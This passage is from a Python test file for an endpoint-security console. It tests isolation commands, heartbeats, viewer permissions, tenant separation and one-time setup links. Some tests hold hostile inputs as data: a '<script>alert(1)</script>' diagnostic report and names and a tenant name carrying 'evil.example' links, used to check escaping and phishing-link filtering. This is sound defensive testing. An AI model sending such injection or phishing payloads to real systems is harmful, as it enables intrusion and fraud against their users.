agent.post(f"/api/v1/commands/{cmds[0]['id']}/data", headers=AUTH, json={"events": ROWS[1:2] + [{"stops": [{"i": "cccccccccccccc02", "p": ROWS[1]["p"], "a": NOW_S - 30, "n": 4, "l": NOW_S - 5}]}]})
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "done", "result": "apps: sent 1"})
pcpage = pc_text(A)
check("実行中のアプリの一覧・起動させない・解除" in pcpage and len(list_commands()) <= 3
      and all(f'href="{PC}{part}"' in pcpage for part in ("", "/log", "/hist", "/apps", "/net", "/guard", "/about", "/settings"))
      and f'<a href="{PC}" class="on" aria-current="page">ホーム</a>' in pcpage and f'<a href="{PC}/about" class="on" aria-current="page">くわしい情報</a>' in pcpage
      and f'<a href="{PC}/settings" class="on" aria-current="page">設定</a>' in pcpage,
      "the PC's pages: its eight parts as tabs, and the list of steps is not filled with the pages' own questions")

# --- isolate: the warning comes before the command ---
note_pages = [A.get(PC + "/isolate").text, A.get(PC).text, A.get(f"/alerts/{first_alert_id}").text]
check(all(ISOLATION_NOTE in visible(t) for t in note_pages)
      and "管理サーバとのやりとりだけは続けます" in ISOLATION_NOTE and "この画面から解除の指示" in ISOLATION_NOTE
      and "再起動しても、切り離しは解除されません" in ISOLATION_NOTE and "パソコン側での操作" in ISOLATION_NOTE,
      "every isolate button comes with the note on how it is undone (from here, or on the PC when that does not arrive)")
conf = A.get(PC + "/isolate").text
check(f'href="{PC}/isolate"' in A.get(PC).text and f'action="{PC}/isolate"' not in visible(A.get(PC).text) and "/isolate" not in A.get("/").text
      and 'name="state" value="on"' in conf
      and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [],
      "the isolate button leads to a confirmation page; opening it queues nothing")
check("再起動すると" not in "".join(visible(t) for t in note_pages) and "再起動すると、切り離しは解除" not in conf,
      "no page says a restart lifts the isolation (it does not: the agent puts it back)")

# --- isolate command flow (host network containment via WFP) ---
r = post(A, f"{PC}/isolate", PC + "/isolate", state="on")
check(r.status_code == 303, "queue-isolate ON returns 303")
check("切り離しの指示を送っています" in pc_line(A), "a queued isolation shows as on its way")
r = agent.get("/api/v1/commands/pending", headers=AUTH)
cmds = r.json()
check(len(cmds) == 1 and cmds[0]["kind"] == "isolate" and cmds[0]["args"] == "on",
      "agent receives its queued isolate=on command")
# a PC that does not say whether it is cut off (it cannot reach us, or an older agent):
# the console infers the state from the silence
check("ネットワークから切り離し中" in pc_line(A) and "切り離し中" in A.get("/").text,
      "after the PC picked the command up it shows as cut off")
db_set(Agent, [Agent.id == agent_ui_id], last_seen=utcnow() + dt.timedelta(minutes=2))
check("ネットワークから切り離し中" not in pc_line(A),
      "a PC that does not report its isolation and talks to the server again no longer shows as cut off")
db_set(Agent, [Agent.id == agent_ui_id], last_seen=utcnow())

# a PC that reports it (the agent isolates by itself and keeps talking to the server)
r = agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.0", "sensor": "kernel", "isolated": False})
with SessionLocal() as s:
    check(r.status_code == 200 and s.get(Agent, agent_ui_id).isolated == 0, "a heartbeat that says 'not isolated' is stored")
r = agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.0"})
with SessionLocal() as s:
    check(r.status_code == 200 and s.get(Agent, agent_ui_id).isolated == 0, "a heartbeat that does not say keeps what was known")
r = agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH,
                json={"state": "done", "result": "isolated (WFP)"})
check(r.status_code == 200, "agent reports isolate result -> 200")
check("ネットワークから切り離し中" in pc_line(A),
      "the result of the isolate command shows the PC as cut off at once, without waiting for a heartbeat")
agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.0", "sensor": "kernel", "isolated": True})
db_set(Agent, [Agent.id == agent_ui_id], last_seen=utcnow() + dt.timedelta(minutes=5))
pc_page = pc_text(A)
check("ネットワークから切り離し中" in pc_line(A) and "切り離し中です" in pc_page,
      "a cut-off PC that keeps talking to the server still shows as cut off")
check('name="state" value="off"' in pc_page and "切り離しを解除する</button>" in pc_page
      and "再起動しても、切り離しは解除されません" in visible(pc_page),
      "a cut-off PC's page offers the release, and says a restart does not lift it")
check(f'href="{PC}/isolate"' not in A.get(PC).text, "a cut-off PC is not offered another isolation")
db_set(Agent, [Agent.id == agent_ui_id], last_seen=utcnow())

# and the restore direction
r = post(A, f"{PC}/isolate", PC, state="off")
check(r.status_code == 303, "queue-isolate OFF returns 303")
check("切り離しの解除を送っています" in pc_line(A) and "切り離しを解除する指示を出しました" in visible(pc_text(A)),
      "a release on its way shows as such")
r = agent.get("/api/v1/commands/pending", headers=AUTH)
cmds = r.json()
check(len(cmds) == 1 and cmds[0]["kind"] == "isolate" and cmds[0]["args"] == "off",
      "agent receives isolate=off (restore)")
check("切り離しの解除を送っています" in pc_line(A), "a release the PC has picked up but not answered still shows as on its way")
agent.patch(f"/api/v1/commands/{cmds[0]['id']}", headers=AUTH, json={"state": "done", "result": "restored (WFP)"})
check("切り離し" not in pc_line(A),
      "after the release was carried out the PC no longer shows as cut off")
# isolated on the PC itself (sheepdog isolate on), with no command from the console
agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.0", "sensor": "kernel", "isolated": True})
check("ネットワークから切り離し中" in pc_line(A), "an isolation started on the PC itself shows in the console")
agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.0", "sensor": "kernel", "isolated": False})
check("ネットワークから切り離し中" not in pc_line(A), "and is gone when the PC says it is released")

# reject bad state values
r = post(A, f"{PC}/isolate", PC, state="haywire")
check(r.status_code == 303, "bad isolate state -> redirected (flash error)")
r = agent.get("/api/v1/commands/pending", headers=AUTH)
check(r.status_code == 200 and r.json() == [],
      "bad isolate state did not queue a command")

# an isolation that has not reached the PC yet can be withdrawn
post(A, f"{PC}/isolate", PC + "/isolate", state="on")
post(A, f"{PC}/isolate", PC + "/isolate", state="on")   # pressing twice queues it once
with SessionLocal() as s:
    n_pending = s.query(Command).filter(Command.kind == "isolate", Command.state == "pending").count()
post(A, f"{PC}/isolate", PC, state="off")
check(n_pending == 1 and agent.get("/api/v1/commands/pending", headers=AUTH).json() == []
      and "切り離し" not in pc_line(A),
      "an undelivered isolation is withdrawn instead of being followed by a release")

# --- contact shown on endpoints: set in the console, delivered by heartbeat ---
r = agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "0.2.0"})
check(r.status_code == 200 and {k: v for k, v in r.json().items() if k != "open_important"} == {"ok": True, "netblock": "", "contact_name": "", "contact_phone": "", "solo": "0", "ai_invite": "0", "purpose": "1", "purpose_wish": "", "purpose_ask": "1", "purpose_held": "0"},
      "heartbeat returns an empty contact before one is set")
r = post(A, "/settings/contact", "/settings", name="佐藤", phone="03-0000-0000")
check(r.status_code == 303, "save contact -> 303")
r = agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "0.2.0"})
check(r.json().get("contact_name") == "佐藤" and r.json().get("contact_phone") == "03-0000-0000",
      "heartbeat returns the tenant's contact")
check(set(r.json()) == {"ok", "open_important", "netblock", "contact_name", "contact_phone", "solo", "ai_invite", "purpose", "purpose_wish", "purpose_ask", "purpose_held"}, "the heartbeat answer keeps its shape")
check("佐藤".encode("utf-8") in r.content, "contact is sent as raw UTF-8 (the agent does not decode \\u escapes)")

# --- a message from the contact: set in the console, delivered by heartbeat while it is up ---
check("職員へのお知らせ" in settings_all(A) and "いま出しているお知らせ" not in settings_all(A),
      "the settings page offers a message to the staff; none is up yet")
r = post(A, "/settings/notice", "/settings", text="  1 月 15 日の午後、\nパソコンの点検をします。  ")
check(r.status_code == 303, "save the message -> 303")
r = agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "0.2.0"})
check(r.json().get("notice") == "1 月 15 日の午後、 パソコンの点検をします。" and r.json().get("notice_at", "").isdigit()
      and abs(int(r.json()["notice_at"]) - time.time()) < 120,
      "heartbeat carries the message as one line, and when it was put up")
check("1 月 15 日の午後".encode("utf-8") in r.content, "...as raw UTF-8")
check("いま出しているお知らせ" in settings_all(A), "the settings page shows the message that is up")
first_at = r.json()["notice_at"]
post(A, "/settings/notice", "/settings", text="1 月 15 日の午後、 パソコンの点検をします。")
check(agent.post("/api/v1/heartbeat", headers=AUTH, json={}).json()["notice_at"] == first_at,
      "saving the same message again does not make it new")
post(A, "/settings/notice", "/settings", text="あ" * 300)
check(len(agent.post("/api/v1/heartbeat", headers=AUTH, json={}).json()["notice"]) == 120, "a long message is cut at 120 characters")
post(A, "/settings/notice", "/settings", clear="1", text="まだ残っている文")
r = agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "0.2.0"})
check("notice" not in r.json() and "notice_at" not in r.json(), "taken down: the heartbeat no longer carries it")
check(set(r.json()) == {"ok", "open_important", "netblock", "contact_name", "contact_phone", "solo", "ai_invite", "purpose", "purpose_wish", "purpose_ask", "purpose_held"}, "...and the answer has its old shape again")

# --- diagnostic information sent from a PC: kept on the PC's page, the newest only ---
check("診断情報" not in pc_text(A), "no diagnostic information before any was sent")
r = agent.post("/api/v1/diag", headers=AUTH, json={"report": "version: 1.0.2.4\nsensor: kernel\n<script>alert(1)</script>\x07\n"})
check(r.status_code == 200 and r.json() == {"ok": True}, "a PC sends diagnostic information")
page = pc_text(A)
check("診断情報" in page and "version: 1.0.2.4" in page and "<script>alert(1)</script>" not in page
      and "&lt;script&gt;alert(1)&lt;/script&gt;" in page and "\x07" not in page,
      "it is on the PC's page as text (markup is shown, not run; control characters are dropped)")
agent.post("/api/v1/diag", headers=AUTH, json={"report": "second report"})
page = pc_text(A)
check("second report" in page and "version: 1.0.2.4" not in page, "a newer one replaces it")
check(agent.post("/api/v1/diag", json={"report": "x"}).status_code in (401, 403), "without the PC's key nothing is taken")
check(agent.post("/api/v1/diag", headers=AUTH, json={"report": "x" * 30000}).status_code == 422, "an oversized report is refused")

# tenant isolation: B's agent gets B's (empty) contact, and B cannot rename A's agent
tokenB = make_token(B)
rb = TestClient(app).post("/api/v1/enroll", json={"token": tokenB, "hostname": "WIN-B", "user": "田中"})
keyB = rb.json()["agent_key"]
r = agent.post("/api/v1/heartbeat", headers={"Authorization": f"Bearer {keyB}"}, json={})
check(r.json().get("contact_name") == "", "tenant isolation: B's agent does not get A's contact")
post(B, f"{PC}/name", "/pcs", display_name="hacked")
check("hacked" not in A.get("/pcs").text, "tenant isolation: B cannot rename A's agent")

# admin renames the PC's user
post(A, f"{PC}/name", PC, display_name="鈴木(経理)")
check('value="鈴木(経理)"' in pc_text(A) and "鈴木(経理)さんのパソコン" in A.get("/").text,
      "admin can rename the PC's user")

# ------------------------------------------------------------------ members and roles
ratelimit._buckets.clear()


def invite(owner, email, role):
    """Owner makes an invite; returns the one-time path (/invite/...) or None."""
    r = owner.post("/settings/members/invite",
                   data={"email": email, "role": role, "csrf": csrf(owner, "/settings")}, follow_redirects=True)
    m = re.search(r'class="code">http://testserver(/invite/[^<]+)<', r.text)
    return m.group(1) if m else None


def join(path, name, pw):
    c = TestClient(app)
    c.get(path)
    # a dead link shows no form; the session's token is the same on every page
    r = c.post(path, data={"name": name, "password": pw, "csrf": csrf(c, "/login")}, follow_redirects=False)
    return c, r


link_v = invite(A, "viewer@acme.test", "viewer")
check(link_v is not None and "viewer@acme.test" in settings_all(A), "the owner gets a one-time invite link")
check("AcmeA" in TestClient(app).get(link_v).text, "the invite page names the tenant")
V, r = join(link_v, "田中", "password-V1")
with SessionLocal() as s:
    a_tid = s.query(User).filter(User.email == "a@acme.test").one().tenant_id
    b_tid = s.query(User).filter(User.email == "b@acme.test").one().tenant_id
    v = s.query(User).filter(User.email == "viewer@acme.test").one()
    v_id = v.id
check(r.status_code == 303 and v.tenant_id == a_tid and v.role == "viewer" and v.name == "田中",
      "accepting the invite creates a viewer in the inviting tenant")
c2, r = join(link_v, "二人目", "password-V2")
with SessionLocal() as s:
    check(s.query(User).filter(User.tenant_id == a_tid).count() == 2 and "この招待は使えません" in c2.get(link_v).text,
          "an invite link works once")

# a viewer can look ...
check("中身を隠した命令" in V.get("/alerts").text and "鈴木" in V.get("/pcs").text, "a viewer sees the tenant's alerts and PCs")
vh = V.get(f"/alerts/{first_alert_id}").text + V.get("/pcs").text + add_page(V) + pc_text(V) + settings_all(V)
check('action="/alerts/' not in vh and "/isolate" not in vh and "/kill" not in vh and "enroll-code" not in vh
      and 'action="/settings/contact"' not in vh and 'action="/settings/notify"' not in vh
      and "/settings/members" not in vh, "a viewer is offered no action")
# ... but cannot act, even with a hand-made request
post(V, "/settings/contact", "/settings", name="X", phone="1")
r = agent.post("/api/v1/heartbeat", headers=AUTH, json={})
check(r.json().get("contact_name") == "佐藤", "viewer cannot change the contact")
post(V, f"{PC}/isolate", "/settings", state="on")
post(V, f"{PC}/kill", "/settings", pid="4242")
r = agent.get("/api/v1/commands/pending", headers=AUTH)
check(r.json() == [], "viewer cannot queue isolate or kill")
check(V.get(PC + "/isolate", follow_redirects=False).status_code == 303, "viewer cannot open the isolate confirmation")
vh = V.get(AUTO).text
check("Acme Backup Service" in vh and f'action="{AUTO}' not in vh, "a viewer sees what starts by itself, without the buttons")
vh = apps_all(V)
check("Acme Backup" in vh and f'action="{APPS}' not in vh and "/vault/ask" not in vh,
      "a viewer sees the programs, without the buttons")
vj = live(V).json()
check(vj["state"] == "view" and "Acme Backup" in vj["html"] and "<form" not in vj["html"]
      and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [], "a viewer's page shows the newest list and never asks the PC for one")
check(post(V, APPS, APPS).headers["location"] == APPS and post(V, APPS + "/stop", APPS, key=K_BK).headers["location"] == APPS
      and post(V, APPS + "/unstop/cccccccccccccc02", APPS).headers["location"] == APPS + "?f=stops"
      and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [], "viewer cannot ask for the programs, stop one, or take one off the list")
post(V, AUTO, AUTO)
post(V, f"{AUTO}/aaaaaaaaaaaaaaa2/off", AUTO)
vpost(V, f"{PC}/vault", PC, EVIL + "2")
check(agent.get("/api/v1/commands/pending", headers=AUTH).json() == [] and f'action="{PC}/vault' not in pc_text(V)
      and vpost(V, f"{PC}/vault/ask", PC, EVIL).status_code == 303,
      "viewer cannot ask for the list, switch an entry, or have a file put away")
r = V.post("/pcs/enroll-code", data={"csrf": csrf(V, "/settings")}, follow_redirects=True)
check(re.search(r"[A-Z2-9]{4}-[A-Z2-9]{4}-[A-Z2-9]{4}", r.text) is None, "viewer cannot issue a registration code")
post(V, f"{PC}/name", "/settings", display_name="viewer-was-here")
post(V, f"/alerts/{first_alert_id}/resolve", "/settings", resolution="benign")
post(V, "/settings/notify", "/settings", emails="viewer@acme.test")
with SessionLocal() as s:
    check(s.get(Agent, agent_ui_id).display_name == "鈴木(経理)" and s.get(Alert, first_alert_id).status == "open"
          and s.get(Tenant, a_tid).notify_email == "",
          "viewer cannot rename a PC, resolve an alert or change who is notified")
check(invite(V, "x1@acme.test", "viewer") is None, "viewer cannot invite")
post(V, f"/settings/members/{v_id}/role", "/settings", role="admin")
with SessionLocal() as s:
    check(s.get(User, v_id).role == "viewer", "viewer cannot promote themself")

# --- one PC: Details is only read; what can be changed or done is in the tab Settings ---
A.get(PC), V.get(PC)                             # (the messages of what was done above are shown and gone)
about, sets = A.get(PC + "/about").text, A.get(PC + "/settings").text
check(f'action="{PC}/' not in about and "<form" not in about.split("</nav>")[-1] and "専門家向けの操作" not in about
      and "パソコン名" in about and "確かめ方と、集める情報" in about and f'href="{PC}/settings"' in about.split("</nav>")[-1],
      "Details has nothing to change: what is read stays, and it says where the settings are")
check(all(f'action="{PC}{part}"' in sets for part in ("/name", "/purpose", "/update-first", "/isolate", "/kill", "/remove"))
      and all(f'id="{k}"' in sets for k in ("name", "purpose", "first", "expert", "remove")) and 'value="鈴木(経理)"' in sets
      and sets.count('name="csrf"') >= 6 and not [w for w in JARGON if w in visible(sets)],
      "Settings has them: who uses the PC, taking a new version first, the steps for a specialist, taking it off the list")
r1 = post(A, f"{PC}/name", PC + "/settings", display_name="鈴木(経理)")
said = A.get(r1.headers["location"]).text
r2 = post(A, f"{PC}/update-first", PC + "/settings")
r3 = post(A, f"{PC}/kill", PC + "/settings", pid="4")
r4 = A.post(f"{PC}/remove", data={"sure": "1", "csrf": "wrong"}, follow_redirects=False)
check([r.status_code for r in (r1, r2, r3, r4)] == [303] * 4 and [r.headers["location"] for r in (r1, r2, r3)] == [PC + "/settings"] * 3
      and r4.headers["location"] == PC + "/settings#remove" and "使っている人の名前を保存しました" in said
      and agent.get("/api/v1/commands/pending", headers=AUTH).json() == [],
      "what is changed there comes back there (nothing is sent back to Details)")
vs = V.get(PC + "/settings").text
rv = post(V, f"{PC}/name", PC + "/settings", display_name="viewer-was-here")
with SessionLocal() as s:
    check("設定を変えられるのは管理者だけです" in vs and "通常の業務" in vs and f'action="{PC}/' not in vs and "鈴木(経理)" in vs
          and "ほかのパソコンと同じときに受け取る" in vs and "/remove" not in vs and "/kill" not in vs
          and rv.headers["location"] == PC + "/settings" and s.get(Agent, agent_ui_id).display_name == "鈴木(経理)"
          and "この操作は管理者だけができます" in V.get(PC + "/settings").text,
          "a viewer sees how the PC is set, without the forms, and a hand-made request changes nothing")
r = B.get(PC + "/settings", follow_redirects=False)
check(r.status_code == 303 and r.headers["location"] == "/pcs" and "鈴木(経理)" not in B.get("/pcs").text,
      "another organization cannot open this PC's Settings")
js = A.get("/static/app.js").text
check('first: "/settings#first"' in js and 'purpose: "/settings#purpose"' in js and 'remove: "/settings#remove"' in js and '"/about#first"' not in js and '"/about#remove"' not in js,
      "a link to where the settings were (…/about#first, /pcs/7#remove) is taken to the tab Settings")
A.get(PC), V.get(PC)

# ------------------------------------------------------------------ personal setup links
inst_dir = pathlib.Path(tempfile.mkdtemp(prefix="sd-installer-"))
settings.installer_dir = str(inst_dir)
ratelimit._buckets.clear()
try:
    # --- a personal setup link: made by an admin, opened by a member of staff, no code typed ---
    import io  # noqa: E402
    import zipfile  # noqa: E402
    from urllib.parse import unquote  # noqa: E402
    from app.models import EnrollmentToken  # noqa: E402
    rel = io.BytesIO()
    with zipfile.ZipFile(rel, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("sheepdog-3.1.0/sheepdogw.exe", b"MZ signed exe bytes" * 50)
        z.writestr("sheepdog-3.1.0/sheepdog.exe", b"MZ other exe")
        z.writestr("sheepdog-3.1.0/server.txt", "https://console.example.org\r\n")
        z.writestr("sheepdog-3.1.0/enroll.txt", "LEFTOVER-CODE")
        z.writestr("sheepdog-3.1.0/driver/sheepdog-sensor.sys", b"\x00\x01sys")
    (inst_dir / "sheepdog-3.1.0.zip").write_bytes(rel.getvalue())

    def make_link(client, name, email="", mail=""):
        r = post(client, "/pcs/setup-link", "/pcs", name=name, email=email, mail=mail)
        assert r.status_code == 303 and r.headers["location"] == "/pcs/add", r.status_code
        page = add_page(client)
        m = re.search(r"/setup/([A-Z0-9]{26})", page)
        return (m.group(1) if m else None), page

    lk, cd = A.get("/pcs/add").text, A.get("/pcs/add?how=code").text
    check("案内を作る" in lk and 'href="/pcs/add?how=code"' in lk and "登録コードを発行する" not in lk
          and "登録コードを発行する" in cd and "案内を作る" not in cd and "/download/installer" in cd,
          "adding a PC is a page of its own, one way at a time: a link for the person, or a code typed by hand")
    check("案内を作る" not in V.get("/pcs/add").text and "登録コードの発行は管理者だけ" in V.get("/pcs/add").text,
          "a viewer is shown the steps, without the forms")
    raw, page = make_link(A, "山田", "yamada@acme.test")
    check(raw is not None and "山田 さんへの案内を作りました" in page and "今だけ表示" in page
          and f"http://testserver/setup/{raw}" in page, "an admin gets a personal setup link for a named person")
    body = re.search(r'<textarea[^>]*>(.*?)</textarea>', page, re.S).group(1)
    check(all(w in body for w in ("山田 さん", "すべて展開", "PAPS, N.P.O.", "コードの入力は要りません", "1 台", f"/setup/{raw}"))
          and not [w for w in JARGON + ("EDR", "エンドポイント") if w in body],
          "the message tells the reader what to do, in plain words")
    mt = re.search(r'href="(mailto:[^"]+)"', page).group(1).replace("&amp;", "&")
    check(mt.startswith("mailto:yamada%40acme.test?subject=") and f"/setup/{raw}" in unquote(mt) and len(mt) < 2000,
          "the admin's own mail program can be opened with a short version (fits a mailto address)")
    check(raw not in add_page(A) and "まだ使われていません" in add_page(A) and "yamada@acme.test" in add_page(A),
          "the link is shown once; afterwards the list says it is waiting")
    with SessionLocal() as s:
        row = s.query(EnrollmentToken).filter(EnrollmentToken.invitee_name == "山田").one()
        check(row.max_uses == 1 and row.uses == 0 and row.mailed_at is None and raw not in (row.token_hash,),
              "only the hash is kept; no mail is claimed when mail is not configured")

    S1 = TestClient(app)          # the member of staff: not signed in
    r = S1.get(f"/setup/{raw}")
    check(r.status_code == 200 and "山田 さんのパソコンに" in r.text and f'href="/setup/{raw}/installer"' in r.text
          and "Acme" in r.text and "no-store" in r.headers["cache-control"] and r.headers["referrer-policy"] == "no-referrer"
          and not [w for w in JARGON if w in r.text], "the link opens a page with the steps, without signing in")
    r = S1.get(f"/setup/{raw}/installer")
    with zipfile.ZipFile(io.BytesIO(r.content)) as z, zipfile.ZipFile(io.BytesIO(rel.getvalue())) as z0:
        names = z.namelist()
        same = all(z.read(n) == z0.read(n) and z.getinfo(n).date_time == z0.getinfo(n).date_time
                   for n in z0.namelist() if not n.endswith("enroll.txt"))
        code_in_zip = z.read("sheepdog-3.1.0/enroll.txt").decode().strip()
    check(r.status_code == 200 and 'filename="sheepdog-3.1.0.zip"' in r.headers["content-disposition"] and same
          and names.count("sheepdog-3.1.0/enroll.txt") == 1 and code_in_zip == raw and len(names) == 5,
          "the installer handed out is the release, byte for byte, plus this person's code beside the exe")
    r = agent.post("/api/v1/enroll", json={"token": code_in_zip, "hostname": "WIN-YAMADA", "os": "Windows",
                                           "version": "1.0.0", "user": "yamada.t"})
    check(r.status_code == 200 and r.json()["agent_key"], "setup registers with the code from the zip (nothing typed)")
    page = A.get("/pcs").text + add_page(A)
    check("山田さんのパソコン" in page or "山田" in page and "WIN-YAMADA" in page, "the PC appears under the name the admin gave")
    check("登録済み" in page and "WIN-YAMADA</a>" in page, "the list of links shows which PC used it")
    r = agent.post("/api/v1/enroll", json={"token": code_in_zip, "hostname": "WIN-THIEF", "os": "Windows"})
    check(r.status_code == 401 and "WIN-THIEF" not in A.get("/pcs").text, "the same link cannot register a second PC")
    r = S1.get(f"/setup/{raw}")
    check(r.status_code == 200 and "もう使われています" in r.text and "/installer" not in r.text
          and S1.get(f"/setup/{raw}/installer", follow_redirects=False).status_code == 303,
          "after use the page says so and hands out nothing")

    raw2, _ = make_link(A, "佐藤")
    check(raw2 and raw2 != raw and "mailto:" not in add_page(A), "a link can be made without a mail address")
    link_id = re.search(r'action="/pcs/setup-links/(\d+)/revoke"', add_page(A)).group(1)
    check(post(B, f"/pcs/setup-links/{link_id}/revoke", "/pcs").status_code == 303
          and S1.get(f"/setup/{raw2}").status_code == 200, "another tenant cannot cancel it")
    check(post(V, f"/pcs/setup-links/{link_id}/revoke", "/pcs").status_code == 303
          and S1.get(f"/setup/{raw2}").status_code == 200 and "案内を作る" not in add_page(V)
          and post(V, "/pcs/setup-link", "/pcs", name="x").status_code == 303
          and "x さん" not in add_page(A), "a viewer can neither make nor cancel a link")
    post(A, f"/pcs/setup-links/{link_id}/revoke", "/pcs")
    r = S1.get(f"/setup/{raw2}")
    check(r.status_code == 404 and "この案内は使えません" in r.text
          and agent.post("/api/v1/enroll", json={"token": raw2, "hostname": "X"}).status_code == 401
          and "取り消し済み" in add_page(A), "a cancelled link opens nothing and registers nothing")
    raw3, _ = make_link(A, "高橋")
    db_set(EnrollmentToken, (EnrollmentToken.invitee_name == "高橋",), expires_at=utcnow() - dt.timedelta(minutes=1))
    check(S1.get(f"/setup/{raw3}").status_code == 404
          and agent.post("/api/v1/enroll", json={"token": raw3, "hostname": "X"}).status_code == 401,
          "an expired link is refused")
    check(S1.get("/setup/" + "A" * 26).status_code == 404 and S1.get("/setup/short").status_code == 404
          and "この案内は使えません" in S1.get("/setup/" + "A" * 26).text, "a made-up link gets the same answer as a dead one")
    check(post(A, "/pcs/setup-link", "/pcs", name="  ").status_code == 303 and "名前を入れてください" in add_page(A)
          and "形が正しくありません" in (post(A, "/pcs/setup-link", "/pcs", name="x", email="a@b"), add_page(A))[1]
          and "形が正しくありません" in (post(A, "/pcs/setup-link", "/pcs", name="x", email="a@b.c,d@e.f"), add_page(A))[1],
          "a missing name or a malformed address makes no link")
    # a typed registration code still registers any number of PCs
    code = make_token(A)
    check(all(agent.post("/api/v1/enroll", json={"token": code, "hostname": f"WIN-C{i}"}).status_code == 200 for i in (1, 2)),
          "a typed registration code is still good for several PCs")

    # mailed by this server when mail is configured
    sent = []
    keep = (settings.smtp_host, settings.smtp_from, mailer.transport, settings.setup_mail_per_hour)
    settings.smtp_host, settings.smtp_from, mailer.transport = "smtp.test", "sheepdog@console.test", sent.append
    settings.setup_mail_per_hour = 2
    ratelimit._buckets.clear()
    try:
        raw4, page = make_link(A, "伊藤", "ito@acme.test", mail="1")
        m = sent[-1] if sent else None
        check(m is not None and m["To"] == "ito@acme.test" and "sheepdog" in m["Subject"] and f"/setup/{raw4}" in m.get_content()
              and "伊藤 さん" in m.get_content() and "メールは送ってあります" in page and "案内のメールを送りました" in page
              and "メール送信済み" in add_page(A), "with mail configured the server sends the message itself")
        n = len(sent)
        make_link(A, "伊藤二", "ito2@acme.test")
        check(len(sent) == n, "no mail goes out unless the admin asked for it")
        make_link(A, "伊藤三", "ito3@acme.test", mail="1")
        _, page = make_link(A, "伊藤四", "ito4@acme.test", mail="1")
        check(len(sent) == n + 1 and "今回は送っていません" in page and "伊藤四 さんへの案内を作りました" in page,
              "past the hourly limit the link is still made, and the admin is told to send it")
        # the allowance is counted in the database: a restart (an empty counter) does not renew it
        ratelimit._buckets.clear()
        _, page = make_link(A, "伊藤五", "ito5@acme.test", mail="1")
        check(len(sent) == n + 1 and "今回は送っていません" in page, "the hourly limit holds across a restart of the server")
        # ...and one address is written to only so often, whoever asks
        settings.setup_mail_per_hour = 50
        from app.models import EnrollmentToken as _Tok  # noqa: E402
        db_set(_Tok, (_Tok.mailed_at.isnot(None),), mailed_at=utcnow() - dt.timedelta(hours=2))
        for i in range(3):
            make_link(A, f"加藤{i}", "kato@acme.test", mail="1")
        n = len(sent)
        _, page = make_link(B, "加藤", "kato@acme.test", mail="1")
        check(len(sent) == n and "この 1 日に何度も案内を送っています" in page, "one address gets only a few of these mails a day, from all organizations together")
        # what an administrator typed cannot put a link of its own into mail this server sends
        r = post(A, "/pcs/setup-link", "/pcs", name="see evil.example/x", email="victim@other.test", mail="1")
        check(len(sent) == n and "リンクになる文字" in add_page(A), "a name that carries an address or a link is refused")
        db_set(Tenant, (Tenant.id == a_tid,), name="AcmeA http://evil.example/login に今すぐ")
        raw7, _ = make_link(A, "小林", "kobayashi@acme.test", mail="1")
        m = sent[-1]
        text7 = m.get_content() + str(m["Subject"])
        check(len(sent) == n + 1 and "evil.example" not in text7 and "http://evil" not in text7 and "://" not in text7.replace(f"http://testserver/setup/{raw7}", "")
              and "「AcmeA http   evil example login に今すぐ」" in text7 and "a@acme.test" not in text7
              and "心当たりのない組織から" in text7,
              "an organization's name cannot carry a link either: the only link in the mail is this server's")
        db_set(Tenant, (Tenant.id == a_tid,), name="AcmeA")
    finally:
        settings.smtp_host, settings.smtp_from, mailer.transport, settings.setup_mail_per_hour = keep

    # the one-file installer: the same signed bytes for everybody, the code in the file's name
    exe = b"MZ" + bytes(range(256)) * 300
    (inst_dir / "sheepdog-setup-3.1.0.exe").write_bytes(exe)
    raw6, page = make_link(A, "中村", "nakamura@acme.test")
    body = re.search(r'<textarea[^>]*>(.*?)</textarea>', page, re.S).group(1)
    check(raw6 and all(w in body for w in ("中村 さん", "受け取ったファイルを開きます", "名前は変えずに", "PAPS, N.P.O.", "コードの入力は要りません",
                                               "PC が保護されました", "詳細情報"))
          and "展開" not in body and "zip" not in body and not [w for w in JARGON if w in body],
          "with the exe on offer the message has one step less: take the file and open it")
    r = S1.get(f"/setup/{raw6}")
    check(r.status_code == 200 and "受け取ったファイルを開きます" in r.text and "展開" not in r.text
          and "PC が保護されました" in r.text and "不明な発行元" in r.text
          and "sheepdog-setup-3.1.0.exe" in r.text and not [w for w in JARGON if w in r.text], "so has the page the link opens")
    r = S1.get(f"/setup/{raw6}/installer")
    code_in_name = re.search(r'filename="sheepdog-setup-3\.1\.0-([A-Z0-9]+)\.exe"', r.headers.get("content-disposition", ""))
    check(r.status_code == 200 and r.content == exe and r.headers["content-type"] == "application/octet-stream"
          and code_in_name is not None and code_in_name.group(1) == raw6 and "no-store" in r.headers["cache-control"]
          and r.headers["referrer-policy"] == "no-referrer",
          "the link hands out the exe untouched (its signature holds); only the file's name carries this person's code")
    # src/setupstub.c takes a run of exactly 26 symbols of this alphabet from the file name
    check(len(raw6) == 26 and set(raw6) <= set("ABCDEFGHJKMNPQRSTUVWXYZ23456789"),
          "the code has the shape the installer looks for in its own name")
    r = agent.post("/api/v1/enroll", json={"token": code_in_name.group(1), "hostname": "WIN-NAKAMURA", "os": "Windows",
                                           "version": "1.0.0", "user": "nakamura"})
    check(r.status_code == 200 and "WIN-NAKAMURA" in A.get("/pcs").text, "setup registers with the code from the file name")
    check(S1.get(f"/setup/{raw6}/installer", follow_redirects=False).status_code == 303
          and S1.get("/setup/" + "A" * 26 + "/installer", follow_redirects=False).status_code == 303,
          "a used link, or one that never existed, gets no file")
    (inst_dir / "sheepdog-setup-3.1.0.exe").unlink()

    # no installer on the server: the page says so instead of failing
    (inst_dir / "sheepdog-3.1.0.zip").unlink()
    for f in inst_dir.glob("sheepdog-*.zip"):
        if f.is_file():
            f.unlink()
    raw5 = None
    with SessionLocal() as s:
